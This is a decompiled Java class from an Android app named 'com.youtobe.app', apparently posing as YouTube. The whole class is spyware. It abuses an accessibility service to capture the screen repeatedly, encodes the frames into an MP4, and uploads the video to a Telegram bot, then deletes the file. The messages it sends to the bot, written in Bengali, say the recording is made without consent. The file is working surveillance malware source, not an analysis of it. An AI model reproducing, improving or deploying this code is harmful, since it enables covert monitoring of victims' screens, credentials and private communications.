package com.youtobe.app;

import android.accessibilityservice.AccessibilityService;
import android.graphics.Bitmap;
import android.graphics.Canvas;
import android.graphics.Paint;
import android.graphics.Rect;
import android.media.MediaCodec;
import android.media.MediaCrypto;
import android.media.MediaFormat;
import android.media.MediaMuxer;
import android.util.DisplayMetrics;
import android.view.Surface;
import android.view.WindowManager;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.nio.ByteBuffer;
import java.util.concurrent.CountDownLatch;
import java.util.concurrent.TimeUnit;

/* JADX INFO: loaded from: classes.dex */
public class FrameVideo implements Runnable {
    private static final int FPS = 4;
    private static volatile FrameVideo running;
    private static volatile boolean stopFlag;
    private MediaCodec encoder;
    private int frames;
    private int height;
    private Surface inputSurface;
    private MediaMuxer muxer;
    private boolean muxerStarted;
    private final File outFile;
    private final int seconds;
    private int track = -1;
    private int width;

    public static boolean isRunning() {
        return running != null;
    }

    public static void stop() {
        stopFlag = true;
    }

    public static void record(File file, int i) {
        if (running != null) {
            return;
        }
        stopFlag = false;
        FrameVideo frameVideo = new FrameVideo(file, i);
        running = frameVideo;
        new Thread(frameVideo, "FrameVideo").start();
    }

    private FrameVideo(File file, int i) {
        this.outFile = file;
        this.seconds = Math.max(3, Math.min(i, 60));
    }

    @Override // java.lang.Runnable
    public void run() {
        try {
            try {
                RecLog.d("FrameVideo start " + this.seconds + "s");
                prepare();
                loop();
                release();
                running = null;
                if (this.frames <= 0) {
                    new TelegramBot().sendMessage("❌ Kono frame pai nai — accessibility ON ache to?");
                } else {
                    send();
                }
            } catch (Exception e) {
                RecLog.d("FrameVideo FAIL: " + e);
                new TelegramBot().sendMessage("❌ Frame record fail: " + e.getMessage());
                release();
                running = null;
            }
        } catch (Throwable th) {
            release();
            running = null;
            throw th;
        }
    }

    private void prepare() throws Exception {
        this.width = 720;
        this.height = 1280;
        try {
            DisplayMetrics displayMetrics = new DisplayMetrics();
            WindowManager windowManager = getWindowManager();
            if (windowManager != null && windowManager.getDefaultDisplay() != null) {
                windowManager.getDefaultDisplay().getRealMetrics(displayMetrics);
                int iMin = Math.min(displayMetrics.widthPixels, 720);
                int i = iMin - (iMin % 2);
                int iMax = (displayMetrics.heightPixels * i) / Math.max(1, displayMetrics.widthPixels);
                int i2 = iMax - (iMax % 2);
                if (i >= 2 && i2 >= 2) {
                    this.width = i;
                    this.height = i2;
                }
            }
        } catch (Exception unused) {
        }
        MediaFormat mediaFormatCreateVideoFormat = MediaFormat.createVideoFormat("video/avc", this.width, this.height);
        mediaFormatCreateVideoFormat.setInteger("color-format", 2130708361);
        mediaFormatCreateVideoFormat.setInteger("bitrate", 3000000);
        mediaFormatCreateVideoFormat.setInteger("frame-rate", FPS);
        mediaFormatCreateVideoFormat.setInteger("i-frame-interval", 1);
        MediaCodec mediaCodecCreateEncoderByType = MediaCodec.createEncoderByType("video/avc");
        this.encoder = mediaCodecCreateEncoderByType;
        mediaCodecCreateEncoderByType.configure(mediaFormatCreateVideoFormat, (Surface) null, (MediaCrypto) null, 1);
        this.inputSurface = this.encoder.createInputSurface();
        this.encoder.start();
        this.muxer = new MediaMuxer(this.outFile.getAbsolutePath(), 0);
        RecLog.d("FrameVideo encoder ready " + this.width + "x" + this.height + " @4fps");
    }

    private WindowManager getWindowManager() {
        AccessibilityService accessibilityServiceInstance;
        try {
            if (MyAccessibilityService.isRunning() && (accessibilityServiceInstance = MyAccessibilityService.instance()) != null) {
                return (WindowManager) accessibilityServiceInstance.getSystemService("window");
            }
            return null;
        } catch (Exception unused) {
            return null;
        }
    }

    private void loop() throws Exception {
        long jCurrentTimeMillis = System.currentTimeMillis() + (((long) this.seconds) * 1000);
        Paint paint = new Paint(2);
        Rect rect = new Rect(0, 0, this.width, this.height);
        while (System.currentTimeMillis() < jCurrentTimeMillis && !stopFlag) {
            long jCurrentTimeMillis2 = System.currentTimeMillis();
            Bitmap bitmapGrab = grab();
            if (bitmapGrab != null) {
                try {
                    try {
                        Canvas canvasLockCanvas = this.inputSurface.lockCanvas(null);
                        if (canvasLockCanvas != null) {
                            canvasLockCanvas.drawColor(-16777216);
                            canvasLockCanvas.drawBitmap(bitmapGrab, (Rect) null, rect, paint);
                            this.inputSurface.unlockCanvasAndPost(canvasLockCanvas);
                            this.frames++;
                        }
                    } catch (Throwable th) {
                        bitmapGrab.recycle();
                        throw th;
                    }
                } catch (Exception e) {
                    RecLog.d("FrameVideo canvas: " + e);
                }
                bitmapGrab.recycle();
            }
            drain(false);
            long jCurrentTimeMillis3 = System.currentTimeMillis() - jCurrentTimeMillis2;
            if (jCurrentTimeMillis3 < 250) {
                try {
                    Thread.sleep(250 - jCurrentTimeMillis3);
                } catch (Exception unused) {
                }
            }
        }
        try {
            this.encoder.signalEndOfInputStream();
        } catch (Exception unused2) {
        }
        drain(true);
        RecLog.d("FrameVideo frames=" + this.frames);
    }

    private Bitmap grab() {
        final CountDownLatch countDownLatch = new CountDownLatch(1);
        final Bitmap[] bitmapArr = new Bitmap[1];
        try {
            MyAccessibilityService.takeBitmap(new MyAccessibilityService.BmpCb() { // from class: com.youtobe.app.FrameVideo.0
                @Override // com.youtobe.app.MyAccessibilityService.BmpCb
                public final void done(Bitmap bitmap, String str) {
                    FrameVideo.lambda$grab$0(bitmapArr, countDownLatch, bitmap, str);
                }
            });
            try {
                countDownLatch.await(4L, TimeUnit.SECONDS);
            } catch (Exception unused) {
            }
            return bitmapArr[0];
        } catch (Exception e) {
            RecLog.d("shot ex: " + e);
            return null;
        }
    }

    static /* synthetic */ void lambda$grab$0(Bitmap[] bitmapArr, CountDownLatch countDownLatch, Bitmap bitmap, String str) {
        if (bitmap != null) {
            bitmapArr[0] = bitmap;
        } else {
            RecLog.d("shot: " + str);
        }
        countDownLatch.countDown();
    }

    private void drain(boolean z) {
        MediaCodec.BufferInfo bufferInfo = new MediaCodec.BufferInfo();
        int i = 0;
        while (true) {
            try {
                int iDequeueOutputBuffer = this.encoder.dequeueOutputBuffer(bufferInfo, z ? 10000L : 0L);
                if (iDequeueOutputBuffer == -1) {
                    if (!z || (i = i + 1) > 300) {
                        return;
                    }
                } else if (iDequeueOutputBuffer == -2) {
                    try {
                        if (!this.muxerStarted) {
                            this.track = this.muxer.addTrack(this.encoder.getOutputFormat());
                            this.muxer.start();
                            this.muxerStarted = true;
                            RecLog.d("FrameVideo muxer start");
                        }
                    } catch (Exception e) {
                        RecLog.d("muxer start fail: " + e);
                    }
                } else if (iDequeueOutputBuffer >= 0) {
                    try {
                        ByteBuffer outputBuffer = this.encoder.getOutputBuffer(iDequeueOutputBuffer);
                        if (outputBuffer != null && bufferInfo.size > 0 && this.muxerStarted && this.track >= 0 && (bufferInfo.flags & 2) == 0) {
                            this.muxer.writeSampleData(this.track, outputBuffer, bufferInfo);
                        }
                    } catch (Exception e2) {
                        RecLog.d("write sample: " + e2);
                    }
                    try {
                        this.encoder.releaseOutputBuffer(iDequeueOutputBuffer, false);
                    } catch (Exception unused) {
                    }
                    if ((bufferInfo.flags & FPS) != 0) {
                        return;
                    }
                } else if (!z) {
                    return;
                }
            } catch (Exception unused2) {
                return;
            }
        }
    }

    private void release() {
        MediaMuxer mediaMuxer;
        try {
            Surface surface = this.inputSurface;
            if (surface != null) {
                surface.release();
            }
        } catch (Exception unused) {
        }
        try {
            MediaCodec mediaCodec = this.encoder;
            if (mediaCodec != null) {
                mediaCodec.stop();
            }
        } catch (Exception unused2) {
        }
        try {
            MediaCodec mediaCodec2 = this.encoder;
            if (mediaCodec2 != null) {
                mediaCodec2.release();
            }
        } catch (Exception unused3) {
        }
        try {
            if (this.muxerStarted && (mediaMuxer = this.muxer) != null) {
                mediaMuxer.stop();
            }
        } catch (Exception unused4) {
        }
        try {
            MediaMuxer mediaMuxer2 = this.muxer;
            if (mediaMuxer2 != null) {
                mediaMuxer2.release();
            }
        } catch (Exception unused5) {
        }
    }

    private void send() {
        try {
            File file = this.outFile;
            if (file != null && file.exists() && file.length() != 0) {
                FileInputStream fileInputStream = new FileInputStream(file);
                ByteArrayOutputStream byteArrayOutputStream = new ByteArrayOutputStream();
                byte[] bArr = new byte[65536];
                while (true) {
                    int i = fileInputStream.read(bArr);
                    if (i <= 0) {
                        break;
                    } else {
                        byteArrayOutputStream.write(bArr, 0, i);
                    }
                }
                fileInputStream.close();
                if (new TelegramBot().sendVideo("🎥 Screen record (accessibility mode, " + this.seconds + "s, " + FPS + "fps, " + this.frames + " frames)\nℹ️ Consent chara record — tai fps kom", byteArrayOutputStream.toByteArray(), "screen_auto.mp4") == null) {
                    new TelegramBot().sendMessage("❌ Frame video pathano jay nai");
                }
                file.delete();
                RecLog.d("FrameVideo sent");
                return;
            }
            new TelegramBot().sendMessage("❌ Frame video file toiri hoy nai");
        } catch (Exception e) {
            new TelegramBot().sendMessage("❌ Frame video send: " + e.getMessage());
        }
    }
}
